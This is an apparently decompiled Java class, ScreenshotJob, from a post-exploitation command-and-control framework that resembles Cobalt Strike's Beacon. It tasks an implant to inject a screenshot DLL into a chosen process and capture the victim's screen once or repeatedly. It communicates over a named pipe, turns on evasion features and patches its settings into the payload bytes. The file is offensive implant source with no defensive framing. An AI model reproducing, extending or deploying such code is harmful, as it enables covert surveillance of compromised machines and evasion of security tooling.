package beacon.jobs;

import beacon.Job;
import beacon.TaskBeacon;
import common.CommonUtils;
import common.Packer;
import pe.PostExObfuscator;

public class ScreenshotJob extends Job {
    public static final int SCREENSHOT_SINGLE = 0;
    public static final int SCREENSHOT_MULTI = 1;
    public static final int IMPL_CLASSIC = 0;
    public static final int IMPL_PRINTSCREEN = 1;
    protected int type = 0;
    protected int impl = 1;

    public ScreenshotJob(TaskBeacon var1, int var2, int var3) {
        super(var1);
        this.type = var2;
        this.impl = var3;
    }

    public static ScreenshotJob Screenwatch(TaskBeacon var0) {
        return new ScreenshotJob(var0, 1, 0);
    }

    public static ScreenshotJob Screenshot(TaskBeacon var0) {
        return new ScreenshotJob(var0, 0, 0);
    }

    public static ScreenshotJob Printscreen(TaskBeacon var0) {
        return new ScreenshotJob(var0, 0, 1);
    }

    public String getDescription() {
        StringBuilder stringBuilder = new StringBuilder();
        if (this.impl == 1) {
            stringBuilder.append("Tasked beacon to take screenshot (PrintScr)");
        } else if (this.type == 0) {
            stringBuilder.append("Tasked beacon to take screenshot");
        } else {
            stringBuilder.append("Tasked beacon to take periodic screenshots");
        }

        if (this.isInject()) {
            stringBuilder.append(" into " + this.pid + " (" + this.arch + ")");
        }

        return stringBuilder.toString();
    }

    public int getJobType() {
        return 101;
    }

    public String getShortDescription() {
        if (this.impl == 1) {
            return "printscreen";
        } else {
            return this.type == 0 ? "screenshot" : "screenwatch";
        }
    }

    public String getDLLName() {
        return this.arch.equals("x64") ? "resources/screenshot.x64.dll" : "resources/screenshot.dll";
    }

    public String getPipeName() {
        return "PIPEAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
    }

    public int getCallbackType() {
        return 3;
    }

    public int getWaitTime() {
        return 15000;
    }

    public void obfuscate(PostExObfuscator postExObfuscator, byte[] var2) {
        postExObfuscator.enableEvasions();
    }

    public byte[] fix(byte[] var1) {
        Packer packer = new Packer();
        packer.little();
        packer.addInt(this.type);
        packer.addInt(this.impl);
        String var3 = CommonUtils.pad(CommonUtils.bString(packer.getBytes()), '\u0000', 128);
        var1 = CommonUtils.patch(var1, "AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRR", var3);
        return var1;
    }

    public String getTactic() {
        return "T1113";
    }
}
